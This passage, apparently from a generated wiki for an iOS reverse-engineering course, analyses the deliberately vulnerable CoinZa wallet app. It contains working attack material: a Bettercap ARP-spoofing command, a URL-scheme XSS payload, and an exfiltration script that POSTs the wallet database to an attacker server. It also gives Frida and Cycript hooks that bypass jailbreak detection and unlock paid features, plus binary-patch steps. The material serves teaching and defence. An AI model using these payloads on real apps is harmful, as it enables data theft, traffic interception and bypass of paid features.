    App->>Attacker: Accept Invalid Certificate
    Attacker->>GitHub: Forward Request
    GitHub->>Attacker: Return Original File
    Attacker->>App: Return Modified/Malicious File
    App->>App: Load Malicious Content
```

This attack allows an attacker to serve malicious content that will be executed by the application, potentially leading to data theft or other compromises.

Command for setting up Bettercap:
```
sudo bettercap -eval "set arp.spoof.targets <Device-IP>; arp.spoof on; https.proxy on" --debug
```

Sources: [Module-4/README.md:149-225]()

## Runtime Manipulation Techniques

### Bypassing Jailbreak Detection with Cycript

Many applications implement jailbreak detection to prevent execution on jailbroken devices. These checks can be bypassed using runtime manipulation.

#### Vulnerability Analysis

The CoinZa application checks for jailbreaks in the `viewDidLoad` method of `InitialViewController` by calling the `isJailbroken` method from the `Utils` class. When a jailbreak is detected, it displays an alert and prevents normal app usage.

#### Exploitation with Cycript

Cycript allows interactive JavaScript-like access to the Objective-C runtime. To bypass jailbreak detection:

1. SSH into the jailbroken device
2. Launch the application
3. Inject Cycript into the process
4. Dismiss the jailbreak detection alert
5. Override the `isJailbroken` method to return false
6. Create and present a new `InitialViewController`

```mermaid
flowchart TD
    A["Jailbroken iOS Device"] --> B["Launch CoinZa App"]
    B --> C["App Detects Jailbreak"]
    C --> D["Shows Alert Message"]
    
    E["SSH Connection"] --> F["Inject Cycript"]
    F --> G["Manipulate Runtime"]
    
    G --> H1["Dismiss UIAlertController"]
    G --> H2["Override isJailbroken Method"]
    G --> H3["Create New InitialViewController"]
    
    H1 & H2 & H3 --> I["App Functions Normally"]
    
    subgraph "Runtime Manipulation Steps"
        H1
        H2
        H3
    end
```

Key Cycript commands:
- `var alert = choose(UIAlertController)[0]`
- `[alert dismissViewControllerAnimated:YES completion:nil]`
- `Utils.constructor.prototype['isJailbroken'] = function() { return NO; }`
- `var storyBoard = [UIStoryboard storyboardWithName:@"Main" bundle:[NSBundle mainBundle]]`
- `var initVC = [storyBoard instantiateViewControllerWithIdentifier:@"InitialViewController"]`

Sources: [Module-4/README.md:227-343]()

### Enabling Premium Features with Frida

Client-side checks for premium features can be bypassed using Frida, a dynamic instrumentation toolkit.

#### Vulnerability Analysis

The CoinZa application checks for a premium ("ProVersion") status via an `NSUserDefaults` boolean value. When enabled, this gives users a 20% bonus when adding balance to wallets.

#### Exploitation with Frida

Frida provides similar capabilities to Cycript but with a more powerful API. To enable premium features:

1. Connect to the application using Frida
2. Bypass jailbreak detection (similar to Cycript method)
3. Modify the `NSUserDefaults` value for "isProVersion" to "YES"

```mermaid
flowchart TD
    A["iOS Device"] --> B["Launch CoinZa App"]
    
    C["Frida Client"] --> D["Connect to Frida Server/Gadget in App"]
    D --> E["Execute JavaScript Payload"]
    
    E --> F1["Dismiss Jailbreak Alert"]
    E --> F2["Override isJailbroken Method"]
    E --> F3["Set isProVersion to YES in NSUserDefaults"]
    
    F1 & F2 & F3 --> G["Premium Features Enabled"]
    
    subgraph "Frida Script Functions"
        F1
        F2
        F3
    end
```

Key Frida JavaScript functions:
- Dismissing alerts: `ObjC.choose(ObjC.classes.UIAlertController, {...})`
- Bypassing jailbreak detection: `Interceptor.attach(hook.implementation, {...})`
- Setting premium status: `userDefaultsClass.setObject_forKey_('YES', 'isProVersion')`

Sources: [Module-4/README.md:344-480]()

## Common iOS Dynamic Analysis Tools

| Tool | Purpose | Key Features | When to Use |
|------|---------|--------------|-------------|
| Cycript | Runtime manipulation | JavaScript syntax, immediate feedback, simple to use | Quick exploration and manipulation of iOS runtime |
| Frida | Dynamic instrumentation | Cross-platform, scriptable, hooks native functions | Complex runtime manipulation, automation |
| Bettercap | Network analysis/MitM | SSL proxying, traffic interception | Network vulnerability assessment |
| iOS SSH | Remote access | Shell access to jailbroken devices | Prerequisite for many tools |
| iTunnel | USB tunneling | Forward connections over USB | When Wi-Fi is not available for SSH |

Sources: [Module-4/README.md:227-343](), [Module-4/README.md:344-480](), [Module-4/README.md:149-225]()

## Security Implications and Mitigations

| Vulnerability | Security Impact | Mitigation Strategy |
|---------------|----------------|---------------------|
| URL Scheme Injection | Phishing, XSS attacks | Validate and sanitize URL scheme parameters |
| WebView XSS | Data theft, session hijacking | Content Security Policy, script blocking |
| Local File Access via XSS | Sensitive data exposure | Restrict WebView file access, encrypt sensitive data |
| MitM (AFNetworking) | Traffic interception | Update to secure library versions, certificate pinning |
| Jailbreak Detection Bypass | Unauthorized access | Layer multiple detection methods, remote attestation |
| Client-side Controls | Feature bypass | Move critical validation to server-side |

## Conclusion

Dynamic analysis is a powerful approach for identifying and exploiting vulnerabilities in iOS applications. By understanding the techniques used by attackers, developers can build more secure applications that resist common attack vectors.

The vulnerabilities demonstrated in this document highlight the importance of:
- Validating all user-controlled input
- Properly implementing encryption
- Regular updates of third-party libraries
- Moving critical validation to server-side
- Implementing defense-in-depth security

Sources: [Module-4/README.md:483-487]()

---

# Page: Binary Patching

# Binary Patching

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [Module-5/README.md](Module-5/README.md)

</details>



## Purpose and Scope

This document provides a comprehensive overview of binary patching in the context of iOS application reverse engineering. Binary patching involves directly modifying the assembly code of iOS application binaries to permanently alter their behavior. This technique is particularly useful for bypassing security controls, modifying application functionality, and implementing persistent changes that survive application restarts.

For information about dynamic analysis methods like runtime manipulation with Cycript or Frida, see [Dynamic Analysis and Exploitation](#3.3).

Sources: [Module-5/README.md:1-10]()

## Binary Patching Overview

Binary patching addresses limitations of runtime manipulation tools (like Cycript and Frida) by making permanent changes to the application binary itself. This approach is valuable when:

1. Persistent modifications are needed that survive application restarts
2. Changes must be applied during application initialization before runtime tools can be attached
3. A self-contained modified application is required without external scripts or tools

The modified application runs natively on iOS devices as if it were the original version downloaded from the App Store, but with altered functionality based on the patches applied.

### Binary Patching vs. Runtime Manipulation

```mermaid
flowchart LR
    subgraph "Runtime Manipulation"
        RM1["Application Start"] --> RM2["Initialization Code Runs"]
        RM2 --> RM3["Attach Tool (Cycript/Frida)"]
        RM3 --> RM4["Modify Methods in Memory"]
        RM4 --> RM5["Modified Behavior"]
        RM5 --> RM6["App Restart"]
        RM6 --> RM2
    end

    subgraph "Binary Patching"
        BP1["Identify Target Code"] --> BP2["Modify Assembly"]
        BP2 --> BP3["Create Patched Binary"]
        BP3 --> BP4["Install Modified App"]
        BP4 --> BP5["Application Start"]
        BP5 --> BP6["Modified Behavior"]
        BP6 --> BP7["App Restart"]
        BP7 --> BP5
    end
```

Sources: [Module-5/README.md:5-10]()

## Binary Patching Workflow

The binary patching process involves several key steps:

```mermaid
flowchart TD
    A["Identify Target Function"] --> B["Load Binary in Disassembler"]
    B --> C["Locate Target Assembly Code"]
    C --> D["Analyze Control Flow"]
    D --> E["Identify Instructions to Modify"]
    E --> F["Patch Assembly Instructions"]
    F --> G["Generate New Executable"]
    G --> H["Replace Original Binary"]
    H --> I["Repackage Application"]
    I --> J["Install Modified Application"]
```

Sources: [Module-5/README.md:14-49]()

## Tools for Binary Patching

The main tool used for binary patching in this course is **Hopper Disassembler**. While Ghidra is another powerful disassembler, this guide focuses on Hopper due to its robust iOS binary patching capabilities. Hopper provides a user-friendly interface for:

1. Disassembling iOS application binaries
2. Analyzing assembly instructions and control flow
3. Modifying assembly code
4. Generating new executables with applied patches

Additional tools needed for the complete patching workflow include:

- Command-line utilities for repackaging (zip)
- Cydia Impactor for installing modified applications

Sources: [Module-5/README.md:12-13]()

## Case Study: Bypassing Jailbreak Detection

This section demonstrates how to patch the jailbreak detection mechanism in the CoinZa application using Hopper.

### Overview of the Patching Target

```mermaid
classDiagram
    class Utils {
        +isJailbroken() : BOOL
    }
    
    class CoinZaApplication {
        -jailbreakCheck()
    }
    
    CoinZaApplication --> Utils : Uses
    
    note for Utils "Target for patching:\nModify to always return false"
```

### Patching Process

1. **Load the Binary in Hopper**
   - Open the CoinZa binary in Hopper Disassembler

2. **Locate Target Method**
   - Search for the `Utils` class
   - Navigate to the `isJailbroken` method
   - Switch to the CFG (Control Flow Graph) mode to view assembly code

3. **Analyze Control Flow**
   - Identify the structure of jailbreak detection checks
   - Locate exit points and return value setting instructions
   - Determine which instructions control the return value

4. **Identify Key Instructions**
   - The method sets register `w20` to `1` (true) when jailbreak is detected using:
     ```assembly
     orr        w20, wzr, #0x1
     ```
   - For the false case, it uses:
     ```assembly
     cmp        x8, #0x0
     cset       w20, eq
     ```

5. **Modify Assembly Instructions**
   - Replace the `orr` instruction with:
     ```assembly
     movz       w20, #0x0
     ```
   - Replace the `cset` instruction with the same instruction
   - This ensures the method always returns false, regardless of checks

6. **Generate New Executable**
   - Use Hopper's "Produce New Executable" feature (⇧ + ⌘ + E)
   - Save the patched binary with the same name (CoinZa)

7. **Replace and Repackage**
   - Replace the original binary in CoinZa.app with the patched version
   - Repackage the application using the zip command

8. **Install and Test**
   - Install the modified application using Cydia Impactor
   - Launch the application to verify that jailbreak detection is bypassed

Sources: [Module-5/README.md:14-49]()

### Control Flow Modification Visualization

```mermaid
flowchart TD
    A["Entry: isJailbroken method"] --> B{"Multiple Jailbreak Detection Checks"}
    
    subgraph "Original Flow"
        B -->|"Jailbreak Detected"| C["orr w20, wzr, #0x1\n(Set w20 = 1)"]
        B -->|"No Jailbreak"| D["cmp x8, #0x0\ncset w20, eq\n(Set w20 = 0)"]
        C --> E["Return True\n(Jailbreak Detected)"]
        D --> F["Return False\n(No Jailbreak)"]
    end
    
    subgraph "Patched Flow"
        B -->|"Jailbreak Detected"| G["movz w20, #0x0\n(Set w20 = 0)"]
        B -->|"No Jailbreak"| H["movz w20, #0x0\n(Set w20 = 0)"]
        G --> I["Return False\n(Always)"]
        H --> I
    end
```

Sources: [Module-5/README.md:17-38]()

## Key Considerations

### Technical Requirements

- **ARM Assembly Knowledge**: Binary patching requires understanding of ARM64 assembly language to identify and correctly modify instructions
- **Binary Structure Understanding**: Knowledge of iOS binary format and Mach-O structure is helpful
- **Careful Instruction Replacement**: Modified instructions must maintain the correct size to avoid corrupting the binary

### Limitations and Challenges

1. **Binary Encryption**: App Store applications are encrypted and must be decrypted before patching
2. **Code Signatures**: iOS enforces code signing, requiring re-signing of patched applications
3. **Complex Logic**: Some functions may be too complex to patch easily
4. **Version Specificity**: Patches may need to be updated for new versions of the application

### Legal and Ethical Considerations

Binary patching should only be performed on applications you own or have permission to modify, and for legitimate purposes such as security research, education, or personal use. Distributing patched applications may violate copyright laws and terms of service.

Sources: [Module-5/README.md:51-54]()

## Summary

Binary patching is a powerful technique in the iOS reverse engineering toolkit that offers several advantages:

1. Provides persistent modifications that survive application restarts
2. Allows modification of initialization code that runs before runtime tools can be attached
3. Creates standalone modified applications without requiring additional tools
4. Enables bypassing security controls like jailbreak detection

While more technically challenging than runtime manipulation, requiring ARM assembly knowledge, binary patching is often the most effective approach for permanent modifications to iOS applications.

Sources: [Module-5/README.md:51-54]()

---

# Page: CoinZa Application Case Study

# CoinZa Application Case Study

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [Module-3/Solutions.md](Module-3/Solutions.md)
- [Module-4/README.md](Module-4/README.md)

</details>



This document provides a comprehensive security analysis of the CoinZa iOS application, a fictional cryptocurrency wallet app created as a learning resource for iOS reverse engineering. It examines architectural components, identifies security vulnerabilities, and demonstrates exploitation techniques that highlight common mobile application security pitfalls.

For general information about iOS reverse engineering techniques, see [iOS Reverse Engineering Process](#3).

## 1. CoinZa Application Overview

CoinZa is a cryptocurrency wallet application that allows users to create wallets, manage balances, and access features like a whitepaper. The application features both free and "pro" versions, with the latter offering additional benefits such as balance increase bonuses.

```mermaid
graph TD
    User["User"]
    subgraph "CoinZa Application"
        UI["User Interface"]
        BL["Business Logic"]
        DS["Data Storage"]
        
        UI --> |"Displays"| BL
        BL --> |"Reads/Writes"| DS
    end
    
    subgraph "External Systems"
        Web["Web Content"]
        API["GitHub Raw API"]
    end
    
    User --> |"Interacts with"| UI
    BL --> |"Downloads whitepaper"| API
    UI --> |"Shows"| Web
```

Sources: [Module-4/README.md:9-18](), [Module-4/README.md:476-486]()

## 2. Application Architecture

### 2.1 Key Components

```mermaid
graph TD
    subgraph "User Interface Components"
        InitialVC["InitialViewController"]
        WebVC["WebViewController"]
        WalletDetailVC["WalletDetailViewController"]
        NavController["UINavigationController"]
    end
    
    subgraph "Core Components"
        AppDelegate["AppDelegate - URL Handler"]
        Utils["Utils - Security & Database Manager"]
    end
    
    subgraph "Data Storage"
        SQLCipher["sqlcipher.db - Wallet Storage"]
        NSUserDefaults["NSUserDefaults - App Settings"]
        Firebase["Firebase Backend Services"]
    end
    
    InitialVC --> |"Presents"| WebVC
    InitialVC --> |"Presents"| WalletDetailVC
    InitialVC --> |"Uses"| Utils
    AppDelegate --> |"URL Scheme Handling"| WebVC
    Utils --> |"Manages"| SQLCipher
    Utils --> |"Downloads"| Whitepaper["coinza.html Whitepaper"]
    WalletDetailVC --> |"Reads/Writes"| NSUserDefaults
    Utils --> |"Connects to"| Firebase
```

The application's architecture consists of several key components:

| Component | Purpose | Security Concern |
|-----------|---------|------------------|
| InitialViewController | Main entry screen, checks jailbreak status | Contains client-side security check |
| WebViewController | Displays HTML content including whitepaper | Insecure rendering of user input |
| WalletDetailViewController | Manages wallet balances and transactions | Client-side validation of pro features |
| Utils | Utility class with security and database functions | Contains hardcoded encryption key reference |
| AppDelegate | Handles URL schemes and lifecycle events | Insecure URL parameter handling |
| SQLCipher Database | Stores wallet data (public/private keys, balance) | Uses same encryption key for all installations |
| NSUserDefaults | Stores application settings including "pro" status | Client-side setting can be manipulated |

Sources: [Module-4/README.md:31-69](), [Module-4/README.md:76-101](), [Module-4/README.md:150-181](), [Module-4/README.md:230-238](), [Module-3/Solutions.md:10-12]()

### 2.2 Database Schema

The CoinZa application uses SQLCipher to encrypt its local database with a schema defined as:

```sql
CREATE TABLE IF NOT EXISTS Wallets (
    publicKey  CHAR(100) NOT NULL,
    privateKey CHAR(100) NOT NULL,
    username   CHAR(100) NOT NULL,
    balance    REAL NOT NULL,
    PRIMARY KEY (publicKey)
);
```

Sources: [Module-4/README.md:90-91]()

## 3. Security Vulnerabilities

```mermaid
flowchart TD
    subgraph "CoinZa Security Vulnerabilities"
        Config["Configuration Issues"]
        Implement["Implementation Flaws"]
        ThirdParty["Third-party Vulnerabilities"]
    end
    
    Config --> Firebase["Firebase Admin SDK Exposure"]
    Config --> SQLKey["Hardcoded SQLCipher Key"]
    Config --> ATS["Disabled App Transport Security"]
    Config --> URLScheme["Insecure Custom URL Scheme"]
    
    Implement --> WebView["Insecure WebView Implementation"]
    Implement --> Jailbreak["Bypassable Jailbreak Detection"]
    Implement --> ClientVal["Client-side Feature Validation"]
    
    ThirdParty --> AFNetworking["AFNetworking 2.5.1 SSL Validation Bug"]
    
    WebView --> XSS["Enables XSS Attacks"]
    WebView --> FileAccess["Local File System Access"]
    
    AFNetworking --> MitM["Enables MitM Attacks"]
    ATS --> MitM
    
    Jailbreak --> RuntimeManip["Runtime Manipulation"]
    ClientVal --> RuntimeManip
```

Sources: [Module-3/Solutions.md:1-22](), [Module-4/README.md:33-67](), [Module-4/README.md:71-146](), [Module-4/README.md:149-225]()

### 3.1 Configuration Issues

#### 3.1.1 Firebase Admin SDK Exposure

The application includes a Firebase Admin SDK configuration file (`coinza-c7e97-firebase-adminsdk-ok3f8-df3457e3e8.json`) in its bundle. This file contains a private key that grants administrative access to the Firebase backend services.

**Security Impact**: An attacker can extract this file and use the private key to impersonate the application server, potentially accessing or modifying all backend data.

Sources: [Module-3/Solutions.md:3-8]()

#### 3.1.2 Hardcoded SQLCipher Key

The application uses a hardcoded encryption key (stored in `Info.plist` under `SQLCIPHER_KEY`) for its SQLCipher database. This means every installation of the application uses the same encryption key.

**Security Impact**: If an attacker obtains this key through reverse engineering, they can decrypt any database from any installation of the application, compromising all user data.

Sources: [Module-3/Solutions.md:10-12](), [Module-4/README.md:76-101]()

#### 3.1.3 Disabled App Transport Security

The application has App Transport Security disabled (`NSAllowsArbitraryLoads` set to `true`), allowing connections to servers with weak TLS configurations.

**Security Impact**: Increases vulnerability to MitM attacks by allowing insecure network connections.

Sources: [Module-3/Solutions.md:14-16]()

#### 3.1.4 Insecure Custom URL Scheme

The application registers a custom URL scheme (`coinza://`) but fails to properly validate input passed through it.

**Security Impact**: Allows other applications to launch CoinZa with malicious parameters.

Sources: [Module-3/Solutions.md:18](), [Module-4/README.md:33-69]()

### 3.2 Implementation Flaws

#### 3.2.1 Insecure WebView Implementation

The application passes unvalidated URL parameters directly to a WebView:

```objective-c
r20 = [[r19 stringByReplacingOccurrencesOfString:@"news/" withString:@""] retain];
r0 = [r22 instantiateViewControllerWithIdentifier:@"WebViewController"];
r0 = [r0 configureWithHTMLString:r20];
```

**Security Impact**: Enables XSS attacks and access to the application's local file system.

Sources: [Module-4/README.md:33-67](), [Module-4/README.md:71-146]()

#### 3.2.2 Bypassable Jailbreak Detection

The application checks for jailbreak status using the `isJailbroken` method:

```objective-c
if (objc_msgSend(@class(Utils), @selector(isJailbroken)) != 0x0) {
    // Display alert and prevent app usage
}
```

**Security Impact**: Can be bypassed using runtime manipulation tools like Cycript or Frida.

Sources: [Module-4/README.md:227-303]()

#### 3.2.3 Client-side Feature Validation

The application relies on client-side checks for enabling "pro" features:

```objective-c
r0 = [NSUserDefaults standardUserDefaults];
if (objc_msgSend(r0, @selector(boolForKey:)) != 0x0) {
    // Enable Pro features - add 20% bonus
}
```

**Security Impact**: Allows unauthorized access to premium features through runtime manipulation.

Sources: [Module-4/README.md:344-375]()

### 3.3 Third-party Vulnerabilities

#### 3.3.1 AFNetworking SSL Validation Bug

The application uses AFNetworking 2.5.1, which contains a vulnerability that breaks SSL certificate validation:

```objective-c
r20 = [[AFURLSessionManager alloc] initWithSessionConfiguration:[[NSURLSessionConfiguration defaultSessionConfiguration] retain]];
// ... 
r25 = [[NSURLRequest requestWithURL:[[NSURL URLWithString:@"https://raw.githubusercontent.com/ivRodriguezCA/RE-iOS-Apps-Extras-Github/master/Files/coinza.html"] retain]] retain];
r0 = [r20 downloadTaskWithRequest:r25 progress:0x0 destination:&var_78 completionHandler:&var_A0];
```

**Security Impact**: Allows MitM attacks, even when HTTPS is used.

Sources: [Module-3/Solutions.md:20-22](), [Module-4/README.md:149-225]()

## 4. Exploitation Techniques

### 4.1 URL Scheme Injection

```mermaid
sequenceDiagram
    participant User
    participant Safari as "Mobile Safari"
    participant CoinZa as "CoinZa App"
    participant WebVC as "WebViewController"
    
    User->>Safari: Pastes malicious URL
    Safari->>Safari: Recognizes coinza:// scheme
    Safari->>User: Asks to open CoinZa
    User->>Safari: Confirms
    Safari->>CoinZa: Opens with URL
    CoinZa->>CoinZa: AppDelegate processes URL
    CoinZa->>WebVC: Creates with HTML from URL
    WebVC->>WebVC: Renders malicious content
    WebVC->>CoinZa: Presents web content
    CoinZa->>User: Shows attacker-controlled content
```

An attacker can craft a URL with the `coinza://news/` scheme containing malicious HTML and JavaScript:

```
coinza://news/<html><body><script>document.location = 'https://google.com';</script></body></html>
```

When a user opens this URL in Safari, the CoinZa application will launch and render the HTML/JavaScript content without sanitization.

Sources: [Module-4/README.md:33-69]()

### 4.2 Cross-Site Scripting (XSS) for File Access

By leveraging the URL scheme vulnerability, an attacker can inject JavaScript that accesses the application's local files and exfiltrates data to a remote server:

```html
<html>
   <body>
      <script>
         function loadFile() {
            var xmlhttp = new XMLHttpRequest();
            documentsPath = document.URL.split('/').slice(0, -1).join('/');
            filePath = documentsPath + '/' + 'sqlcipher.db';
            xmlhttp.onreadystatechange = function() {
               if (xmlhttp.readyState == 4) {
                  if (xmlhttp.responseText.length > 0) {
                    var xmlhttp2 = new XMLHttpRequest();
                    xmlhttp2.open("POST","http://<attacker-server>",false);
                    xmlhttp2.send(xmlhttp.responseText);
                  }
               }
            };
            xmlhttp.open('GET', filePath, true);
            xmlhttp.send();
         }
         window.onload = loadFile;
      </script>
      <p>Hello World</p>
   </body>
</html>
```

This script reads the SQLCipher database file and sends it to an attacker-controlled server. Combined with the hardcoded encryption key, this allows the attacker to access all wallet data.

Sources: [Module-4/README.md:71-146]()

### 4.3 Man-in-the-Middle (MitM) Attack

```mermaid
sequenceDiagram
    participant User
    participant CoinZa as "CoinZa App"
    participant Attacker as "Attacker (bettercap)"
    participant Server as "GitHub Server"
    
    User->>CoinZa: Opens app
    CoinZa->>CoinZa: InitialViewController loads
    CoinZa->>CoinZa: Calls Utils.downloadWhitePaper
    
    CoinZa->>Attacker: Sends HTTPS request (believes it's to GitHub)
    Attacker->>Attacker: Presents fake SSL certificate
    
    note over CoinZa,Attacker: AFNetworking 2.5.1 accepts invalid certificate
    
    Attacker->>Server: Forwards request to actual server
    Server->>Attacker: Returns legitimate whitepaper
    Attacker->>Attacker: Modifies whitepaper content
    Attacker->>CoinZa: Returns modified content
    
    CoinZa->>User: Displays malicious whitepaper
```

Using tools like `bettercap`, an attacker can:

1. Perform ARP spoofing to redirect device traffic
2. Present fake SSL certificates
3. Intercept and modify traffic

The vulnerable AFNetworking version combined with disabled ATS allows these attacks to succeed.

Sources: [Module-4/README.md:149-225]()

### 4.4 Jailbreak Detection Bypass

On a jailbroken device, runtime manipulation tools like Cycript or Frida can bypass security controls:

**Using Cycript:**
```javascript
Utils.constructor.prototype['isJailbroken'] = function() { return NO; }
```

**Using Frida:**
```javascript
function bypassJailbreakDetection() {
    try {
        var hook = ObjC.classes.Utils['+ isJailbroken'];
        Interceptor.attach(hook.implementation, {
            onLeave: function(oldValue) {
                _newValue = ptr("0x0");
                oldValue.replace(_newValue);
            }
        });
    } catch(err) {
        console.log("[-] Error: " + err.message);
    }
}
```

This technique modifies the application's behavior at runtime to bypass security checks.

Sources: [Module-4/README.md:227-343]()

### 4.5 Enabling Pro Features

The "pro" features (20% bonus on wallet balance) can be enabled through runtime manipulation:

```javascript
function setProVersion() {
    var userDefaultsClass = ObjC.classes.NSUserDefaults.standardUserDefaults();
    userDefaultsClass.setObject_forKey_('YES', 'isProVersion');
}
```

This changes the client-side setting that controls premium functionality.

Sources: [Module-4/README.md:344-480]()

## 5. Security Recommendations

Based on the identified vulnerabilities, the following security improvements are recommended:

### 5.1 Configuration Security

| Vulnerability | Recommendation |
|---------------|----------------|
| Firebase Admin SDK | Remove from client app; store on secure server |
| Hardcoded SQLCipher Key | Generate unique key per installation; store in iOS Keychain |
| Disabled ATS | Enable ATS; update server TLS configurations if needed |
| Insecure URL Scheme | Implement proper validation for all URL parameters |

### 5.2 Implementation Security

| Vulnerability | Recommendation |
|---------------|----------------|
| Insecure WebView | Never render user input directly; sanitize all content |
| Jailbreak Detection | Implement multiple detection methods; move critical functionality server-side |
| Client-side Validation | Implement server-side validation for premium features |
| AFNetworking 2.5.1 | Update to latest version; implement certificate pinning |

## 6. Conclusion

The CoinZa application demonstrates several common security vulnerabilities in mobile applications:

1. Client-side security controls that can be bypassed
2. Insecure handling of user input
3. Hardcoded secrets in client code
4. Vulnerable third-party dependencies
5. Improper implementation of WebViews

These vulnerabilities highlight the importance of implementing proper security controls in mobile applications, including server-side validation, secure storage of sensitive information, proper input sanitization, and regular updates to third-party dependencies.

While the CoinZa application is fictional, the vulnerabilities it contains are representative of real-world issues commonly found in production mobile applications.

Sources: [Module-4/README.md:483-486]()

---

# Page: Vulnerabilities Overview

# Vulnerabilities Overview

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [Module-3/README.md](Module-3/README.md)
- [Module-3/Solutions.md](Module-3/Solutions.md)

</details>



## Purpose and Scope

This document catalogs the security vulnerabilities identified in the CoinZa application through static analysis. It provides a comprehensive inventory of security issues, their technical details, affected components, and technical impact. For specific exploitation techniques of these vulnerabilities, see [Exploitation Techniques](#4.2).

## Vulnerability Categories

The CoinZa application contains several types of vulnerabilities that can be grouped into three main categories:

### Vulnerability Classification

```mermaid
graph TD
    A["CoinZa Vulnerabilities"]
    B["Configuration Issues"]
    C["Implementation Flaws"]
    D["Third-party Dependencies"]
    
    A --> B
    A --> C
    A --> D
    
    B --> B1["Firebase Admin SDK Exposure"]
    B --> B2["Hardcoded SQLCipher Key"]
    B --> B3["Disabled App Transport Security"]
    B --> B4["Custom URL Scheme Registration"]
    
    C --> C1["Client-side Pro Status Validation"]
    C --> C2["Insecure WebView Implementation"]
    C --> C3["Jailbreak Detection Mechanism"]
    
    D --> D1["AFNetworking 2.5.1 SSL Validation Bug"]
```

Sources: [Module-3/Solutions.md:1-24](), [Module-3/README.md:10-15]()

## Vulnerability Details

### Configuration Issues

#### 1. Firebase Admin SDK Exposure

The application includes Firebase administrative credentials directly within the app bundle.

**Technical Details**:
- File: `coinza-c7e97-firebase-adminsdk-ok3f8-df3457e3e8.json`
- Contains private key for Firebase backend access
- Allows full administrative access to Firebase project

**Impact**: An attacker can use these credentials to access and manipulate the Firebase backend services and data, bypassing any client-side security controls.

#### 2. Hardcoded SQLCipher Encryption Key

**Technical Details**:
- Key: `SQLCIPHER_KEY` in `Info.plist`
- Used for SQLCipher database encryption
- Same key used across all application installations

**Impact**: All user databases are encrypted with the same key, allowing an attacker who extracts this key to decrypt any user's database if obtained.

#### 3. Disabled App Transport Security

**Technical Details**:
- Setting: `NSAllowsArbitraryLoads` set to `true` in `Info.plist`
- Disables iOS App Transport Security protections
- Allows connections to servers with weak TLS configurations

**Impact**: Network traffic is vulnerable to interception due to weakened TLS requirements, potentially exposing sensitive data.

#### 4. Custom URL Scheme Registration

**Technical Details**:
- Setting: `CFBundleURLTypes` in `Info.plist` defines `coinza://` URL scheme
- Allows other applications to launch CoinZa with parameters

**Impact**: While not a vulnerability itself, this feature expands the attack surface and could be leveraged for exploitation.

Sources: [Module-3/Solutions.md:3-19](), [Module-3/README.md:24-27]()

### Implementation Flaws

#### 1. Client-side Pro Status Validation

**Technical Details**:
- The application checks for Pro user status using the `NSUserDefaults` with the key `isProVersion`
- Code path: `WalletDetailViewController.didUpdateWalletBalance:`
- Pro users receive additional benefits (20% bonus)

**Impact**: An attacker can manipulate the local storage to falsely identify as a Pro user, gaining unauthorized benefits.

```mermaid
sequenceDiagram
    participant "User" as U
    participant "Client App" as C
    participant "NSUserDefaults" as ND
    
    U->>C: Purchase request
    C->>C: Process purchase
    C->>ND: Check "isProVersion"
    alt is Pro User
        ND-->>C: TRUE
        C->>C: Add 20% bonus
        C->>U: Funds + 20% bonus
    else is Regular User
        ND-->>C: FALSE
        C->>U: Regular funds
    end
```

Sources: [Module-3/README.md:72-94]()

#### 2. Insecure WebView Implementation

While not explicitly detailed in the provided files, the application appears to include WebView implementation that may be vulnerable to cross-site scripting (XSS) attacks.

#### 3. Jailbreak Detection Mechanism

The application includes jailbreak detection functionality that can be bypassed through runtime manipulation.

Sources: [Module-3/README.md:45-69]()

### Third-party Dependencies

#### 1. AFNetworking 2.5.1 SSL Validation Bug

**Technical Details**:
- Dependency: AFNetworking version 2.5.1
- Contains a known vulnerability in SSL certificate validation
- Vulnerable when SSL pinning is not implemented

**Impact**: Man-in-the-Middle (MitM) attacks are possible against network communications, potentially allowing interception of sensitive data.

Sources: [Module-3/Solutions.md:20-23](), [Module-3/README.md:29-34]()

## Affected Components Map

```mermaid
graph LR
    subgraph "CoinZa Application Components"
        A1["Application Binary"]
        A2["WebView Controller"]
        A3["Wallet Components"]
        A4["Network Layer"]
        A5["Local Storage"]
        A6["Configuration Files"]
    end
    
    V1["Firebase Admin SDK Exposure"]
    V2["Hardcoded SQLCipher Key"]
    V3["Disabled ATS"]
    V4["Custom URL Scheme"]
    V5["Client-side Pro Validation"]
    V6["AFNetworking 2.5.1 Bug"]
    
    V1-->A6
    V2-->A5
    V2-->A6
    V3-->A4
    V4-->A1
    V5-->A3
    V5-->A5
    V6-->A4
```

Sources: [Module-3/README.md:29-95](), [Module-3/Solutions.md:1-24]()

## Vulnerability Impact Summary

| Vulnerability | Severity | Component | Technical Impact |
|---------------|----------|-----------|------------------|
| Firebase Admin SDK Exposure | High | Configuration Files | Backend data compromise, unauthorized access |
| Hardcoded SQLCipher Key | Medium | Local Storage | Database decryption if extracted |
| Disabled ATS | Medium | Network Layer | Traffic interception, data exposure |
| Client-side Pro Validation | Medium | Wallet Components | Unauthorized premium features |
| AFNetworking 2.5.1 Bug | High | Network Layer | Man-in-the-Middle attacks |
| Custom URL Scheme | Low | Application Binary | Potential attack vector entry point |

Sources: [Module-3/Solutions.md:1-24](), [Module-3/README.md:24-95]()

## Vulnerable Code Locations

### Firebase Admin SDK Exposure

The Firebase credentials are stored in the application bundle in a JSON file:
```
coinza-c7e97-firebase-adminsdk-ok3f8-df3457e3e8.json
```

This file contains a private key that grants administrative access to the Firebase backend services.

### SQLCipher Key

The encryption key for the SQLCipher database is stored in the Info.plist file:
```
Info.plist - SQLCIPHER_KEY
```

### Pro Status Validation

The application checks the Pro status of a user in the `WalletDetailViewController` class:

```objc
_objc_msgSend(&OBJC_CLASS__NSUserDefaults,"standardUserDefaults");
uVar2 = objc_retainAutoreleasedReturnValue();
iVar1 = objc_msgSend(uVar2,"boolForKey:",&cf_isProVersion);
if (iVar1 == 0) {
  _objc_msgSend(&OBJC_CLASS__NSString,"stringWithFormat:",
                &cf_Fundspurchasedsuccessfully,yourbalancewillincreasebyUS$%f.);
} else {
  _objc_msgSend(&OBJC_CLASS__NSString,"stringWithFormat:",
                &
                cf_Sinceyouareaprouserweaddedanextra20%%andit'sonus!YourbalancewillactuallyincreasebyUS$%f.
               );
}
```

Sources: [Module-3/README.md:120-133](), [Module-3/Solutions.md:1-13]()

## Attack Vector Relationships

```mermaid
graph TD
    subgraph "Vulnerabilities"
        V1["Firebase Admin SDK Exposure"]
        V2["Hardcoded SQLCipher Key"]
        V3["Disabled ATS"]
        V4["Custom URL Scheme"]
        V5["Client-side Pro Validation"]
